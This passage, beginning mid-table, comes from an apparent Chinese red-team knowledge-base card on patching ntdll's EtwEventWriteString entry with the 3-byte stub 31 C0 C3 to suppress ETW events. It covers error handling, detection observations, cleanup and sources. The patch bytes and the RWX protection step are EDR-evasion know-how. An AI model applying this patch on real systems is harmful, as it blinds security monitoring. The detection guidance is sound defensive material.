| `--selftest` | 四层配置合并与校验后输出计划摘要（目标导出、桩字节、长度、日志级别、测试字符串长度、保持毫秒），不调用模块/内存 API、不注册 Provider | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常补丁流程 | 导出存在且入口与磁盘一致：保存原字节→写桩→触发对照→恢复原字节→注销 Provider | 0 | `E_OK`（`export.resolved`/`patch.applied`/`patch.restored`） |
| 入口已是 `<PATCH_BYTES>` | 记录 `patch.already_patched`，跳过写入，不恢复也不覆盖未知环境；仍注册 Provider 触发一次后注销 | 0 | `E_OK`（幂等） |
| `EtwEventWriteString` 导出缺失 | 写 `export.absent`（WARN，`rc=1`），提示回退到 [EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）或 [NtTraceEvent 与 EtwEventWriteFull 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32），不写任何内存 | 1 | `E_NOT_FOUND`（`fatal`） |
| 入口首 3 字节与磁盘不一致且不等于 `<PATCH_BYTES>` | 视为已被 EDR/安全产品 hook 或未知 prologue，记录内存/磁盘字节后拒绝写入，避免覆盖跳转前缀造成指令错位 | 3 | `E_VERIFY`（`hook.reject`/`fatal`） |
| `ntdll` 不在 System32、导出地址在 `ntdll` 映像外、磁盘导出缺失/为 forwarder、PE/节表映射失败 | 在改页保护前拒绝；不注册 Provider、不写内存 | 3 | `E_VERIFY`（`fatal`） |
| 入口页非 `MEM_COMMIT`/`MEM_IMAGE`/可执行，或为 GUARD/NOACCESS | `query_executable_page` 拒绝，不调用 `VirtualProtect` | 3 | `E_VERIFY`（`fatal`） |
| `VirtualProtect` 改 RWX 或还原保护被拒（`ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`） | 映射为权限错误；若发生在写入后，`apply_patch` 尝试按保存原字节回滚 | 4 | `E_PERM`（`fatal`） |
| 写入后回读字节不符或页保护未回到 `old` | 判定校验失败，`apply_patch` 尝试回滚原字节并记 `patch.rollback`；回滚也失败则记 `patch.rollback_failed` | 3 | `E_VERIFY`（`patch.rollback`/`fatal`） |
| `EtwEventRegister` 返回非 0 或句柄为 0；`EtwEventWriteString` 触发返回非 0 | 抛出 `E_VERIFY`；若此前已写入补丁，`catch` 先恢复原字节再注销 Provider | 3 或 4 | `E_VERIFY`（`patch.rollback`/`fatal`）；若恢复被拒可为 `E_PERM` |
| 补丁后保持窗口被终止或发生其它异常 | 程序内 `catch` 尝试恢复原字节并注销 Provider；若进程被强杀，补丁随进程退出消失，自建靶场可直接重启进程或回滚快照 | 由终止方式决定 | `patch.rollback` / `patch.rollback_failed`（如运行） |
| 显式 `--config`/`CSKF_CONFIG` 不存在、未知参数/缺值、`log_level` 非枚举、`patch_bytes` 非 3 字节十六进制、`test_string` 为空/超长/非 UTF-8/控制字符、`--hold-ms` 越界 | 配置或参数校验失败 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB；已知字段类型非字符串 | 文件层/字段校验失败 | 3 | `E_JSON` / `E_VERIFY`（`fatal`） |
| 配置文件读取被拒；磁盘 `ntdll` 读取被拒 | 权限错误 | 4 | `E_PERM`（`fatal`） |
| 其它 I/O、`VirtualQuery`/`FlushInstructionCache` 非权限失败、未预期异常 | 系统错误或兜底 `E_INTERNAL` | 2 | `E_INTERNAL`（`fatal`） |

## 对应检测观测

以下观测点按库内 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2 节、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节、[ETW 架构与绕过来源说明](../../../../参考资料/来源说明/红队与对抗/ETW架构与绕过.md) 与 [EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md) 整理；本卡只做文档核对，未在实机采集事件，事件号、字段与规则阈值需在目标 Windows 版本核对，库内该卡专属检测规则名与映射条目**写卡时回填**。

- **`ntdll` `.text` 与磁盘/KnownDlls 副本不一致（跨视角比对）**：本卡把 `EtwEventWriteString` 入口首 3 字节改为 `31 C0 C3`（`33 C0 C3` 为等价编码，规则应同时覆盖两者）。静态文件哈希对“仅进程内存改写、磁盘不改”无效，检测需比较**运行中进程**的 `ntdll.dll` 内存映像与可信副本：可从 `\KnownDlls\ntdll.dll` 节对象或 System32 磁盘 PE 导出表取原 prologue，与目标进程 `ReadProcessMemory` / PPL 驱动读取的入口字节比较；或对整个 `.text` 计算哈希/对导出函数入口做钩子扫描（pe-sieve、Moneta 类思路）。注意本卡程序在退出前会恢复原字节，窗口期内才可见 3 字节差异；`VirtualProtect` 把页短暂改为 `PAGE_EXECUTE_READWRITE`（0x40）再还原（0x20），页保护轮询（10–100 ms）可能错过 RWX 窗口。仅凭“入口字节与磁盘不一致”不能直接定性：EDR/安全产品合法内联钩子、Windows 更新后的映像差异、调试器断点（`0xCC`）与其它 ETW 绕过工具也会造成差异；应结合模块路径、导出表完整性与调用栈判断。

- **依赖 `EtwEventWriteString` 的 Provider 事件断档而其他写入路径正常**：补丁只静音经当前进程 `ntdll!EtwEventWriteString` 的字符串事件。可在隔离靶场自建 ETW 会话，同时启用自身 `EventWrite` / `EventWriteEx` / TraceLogging 路径与 `EventWriteString` 路径，做“补丁前—补丁后—恢复后”三段计数：补丁后应看到字符串事件流为零，而 `EtwEventWrite`/`EtwEventWriteFull`/`EtwEventWriteTransfer`、`EtwEventWriteEx`、`EventEnabled`/`.NET IsEnabled()`、内核 Provider（`Microsoft-Windows-Kernel-Process` 等）与 ETW-TI 仍正常产出，`EventsLost`/`RealTimeBuffersLost` 不增。卡内自备测试 Provider GUID（`{7C1E2D3A-4B5C-4D6E-8F90-0A1B2C3D4E5F}`）可用于受控对照：外部会话启用该 GUID 且过滤覆盖 `Level=2`/`Keyword=0x1` 时，`trigger.before` 与 `trigger.after_restore` 对应事件出现，`trigger.after_patch` 对应事件缺失。该判读依赖目标构建上 `EventWriteString` 确实转发到 `ntdll!EtwEventWriteString`、且该 Provider 走字符串写入路径，须在目标版本核对。

- **ETW-TI 与内核内存保护观测面**：`Microsoft-Windows-Threat-Intelligence`（`{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）内核内存保护类事件可记录对 `ntdll` `MEM_IMAGE` 页的 `VirtualProtect`/`NtProtectVirtualMemory` 调用，通常带 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 与 `CallStack`/`Rip`（字段随 Windows build 变化）；订阅 TI 需要 Anti-Malware PPL 或更高权限（见 [EtwTiViewer 拆解注释 04](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/拆解注释/04-EtwTiViewer-ETW-TI消费与驱动转发.md)）。本卡进程不跨进程，**不会**触发 Sysmon 8（`CreateRemoteThread`）或 10（`ProcessAccess`）；Sysmon 本身没有通用的“页保护切换”事件，因此不能凭“Sysmon 无告警”判断无补丁。

- **进程内 Provider 注册与触发痕迹**：程序调用 `ntdll!EtwEventRegister` 注册固定隔离 GUID，调用 `EtwEventWriteString` 触发字符串写入，再调用 `EtwEventUnregister` 注销；这些是当前进程内事件，内核 ETW 会话若启用 Provider 注册/回调追踪，或 EDR 监控 `EtwEventRegister`/`EtwEventWriteString` 调用，可见异常注册与短生命周期自备 Provider。`EtwEventWriteString` 名称字符串（ASCII/UTF-16）出现在样本内存或二进制中可作为 loader/工具定位导出的线索，但合法程序亦会调用该 API，需与 `ntdll` 代码页改写或 `VirtualProtect` 行为关联。

- **宿主与关联事件**：运行本卡编译产物可见进程创建（Sysmon 1 的 `Image`/`CommandLine`/`ParentImage`/`Hashes`，安全日志 4688，若主机启用相应审计）；`ntdll.dll` 进程启动即已加载，补丁不产生新的 `ImageLoad`（Sysmon 7），也一般不产生 Sysmon 11 文件事件（除读取配置/磁盘 `ntdll` 与 `stderr` 重定向）。字段与采集基线见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)；主机侧规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

- **ATT&CK 回填与误报面**：本卡对应 **`T1562.006` Impair Defenses: Indicator Blocking**（<https://attack.mitre.org/techniques/T1562/006/>），库内 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 将 `EtwEventWrite` 系列入口字节、`ntdll` 代码页权限变更与事件缺口列为观测点；本卡沿用并链接该映射。误报来自合法 EDR/反作弊内联钩子（入口字节与磁盘不一致）、Windows 构建热补丁/版本差异、正常无会话监听导致“无事件但返回 0”、会话 Level/Keyword/Filter 过滤与 `EVENT_ENABLE_PROPERTY_EXCLUDE_INPRIVATE` 设计性排除、以及采集器自身故障导致的丢事件。建议以“同进程 `ntdll` 入口字节 + 页保护变更 + 字符串事件相对基线断档 + 其它写入路径仍正常”多源关联，不把单点现象作为定性依据。

## 清理与回滚

- **程序内自动恢复**：正常路径在保持窗口结束后调用 `restore_patch` 把保存的原首 3 字节写回入口，按 `old` 还原页保护并回读校验；任一步骤失败时 `catch` 先尝试恢复原字节再注销 Provider；`apply_patch` 写入失败也会先按保存的原字节尝试回滚并记 `patch.rollback`。入口本来已是 `<PATCH_BYTES>` 时程序不写也不“恢复”，避免覆盖他人已打补丁；如需处理这种环境，应在隔离快照中确认来源后单独处置。
- **进程退出即回滚内存**：补丁只存在于当前自有进程的 `ntdll` 内存映像中，不修改磁盘 `System32\ntdll.dll`，不写注册表、服务、计划任务或启动项。即使程序被强制终止或 `--hold-ms` 期间被杀，补丁也只随该进程退出而消失；若 `patch.rollback_failed` 出现或恢复函数本身被拒（例如页保护异常），终止该自有靶场进程或回滚测试虚拟机快照即可，不手工编辑系统 DLL。自备测试 Provider 的注册同样随进程退出释放；正常路径会显式 `EtwEventUnregister`。
- **复验方法**：运行 `EtwEventWriteString补丁.exe --selftest` 确认配置与计划输出且退出 0；正常流程后检查 `stderr` 最后阶段日志（成功应含 `patch.restored`、`trigger.after_restore`、`provider.unregistered`，失败含 `patch.rollback` 或 `fatal`）；在隔离靶场用新进程或外部只读采集器比较运行中与磁盘/KnownDlls 的 `ntdll` 导出入口字节，确认补丁窗口外首字节回到原值；若启用了自建 ETW 会话，确认已停止且 `.etl` 归档按需删除。
- **删除测试产物与恢复环境**：删除编译产生的 `EtwEventWriteString补丁.exe`、`.obj`、重定向的 `stderr` 日志与临时 `cskf.json`，清理采集到的 `.etl`/`.evtx` 副本；清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_PATCH_BYTES`、`CSKF_TEST_STRING`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_PATCH_BYTES CSKF_TEST_STRING`）；若为查看事件断档修改过主机 ETW 会话或 Sysmon 配置，用备份配置恢复并复验；核对仓库只保留本卡 Markdown，无二进制、日志、配置或证书残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡格式、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-195 需求行；本次按限制只写卡文件，未改清单与其他文件）。
- [ETW 架构与绕过：机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节、[检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2、3.3 节、[来源说明：ETW架构与绕过](../../../../参考资料/来源说明/红队与对抗/ETW架构与绕过.md)：ETW Provider 写入分层、`EtwEventWrite` 系列入口补丁与观测面、许可范围（静态阅读，未实机验证）。
- 同主题已交付参考卡：[ETW EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31，`EtwEventWrite` 3 字节桩与回退建议）、[ETW EtwEventWriteFull 与 NtTraceEvent 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32，各用户态写入导出差异与调用链约定）。
- 归档官方文档（库内原文）：[Writing Manifest-based Events](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/writing-manifest-based-events.md) 第 23 行（`EventWrite`/`EventWriteString` 用途）、[EventWrite function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwrite.md)（成功返回与无会话监听语义）、[EventRegister function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventregister.md)、[EventWriteString function（公开 API 页面）](https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwritestring)。
- 检测与采集入口：[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[EtwTiViewer-ETW-TI 消费与驱动转发拆解注释 04](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/拆解注释/04-EtwTiViewer-ETW-TI消费与驱动转发.md)。

### 官方文档、标准与外部出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本/说明 | 许可 |
| --- | --- | --- | --- | --- |
| Writing Manifest-based Events | Microsoft（win32/desktop-src） | <https://learn.microsoft.com/en-us/windows/win32/etw/writing-manifest-based-events> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`，文档 `ms.date 05/31/2018` | 文档 CC BY 4.0 |
| EventWrite function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwrite> | 库内归档，文档 `ms.date 12/05/2018`；无会话监听也返回 `ERROR_SUCCESS` | 文档 CC BY 4.0 |
| EventWriteString function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwritestring> | 公开文档页；本卡调用的是其 ntdll 下游导出 `EtwEventWriteString`，签名与转发须按目标构建核对 | 文档 CC BY 4.0 |
| VirtualProtect function (memoryapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> | 页保护修改与旧保护输出；按 4 KiB 页粒度生效 | 文档 CC BY 4.0 |
| FlushInstructionCache function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 刷新当前进程指令缓存；x64 一致性说明以官方页为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际以 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK T1562.006 Impair Defenses: Indicator Blocking | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/006/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本卡文字与所附 C++17 单文件源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、PE 结构名、事件 GUID、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；上游归档文档按各自许可保留，本卡未复制第三方源码。文中固定测试 Provider GUID、`127.0.0.1` 仅用于隔离靶场示例（本卡不建立网络连接），占位符 `<PATCH_BYTES>`、`<TEST_STRING>` 与示例时间戳、RVA、字节均为占位或虚构值，不含真实地址、令牌、凭据、密钥与恶意载荷。

取得日期：2026-12-23。
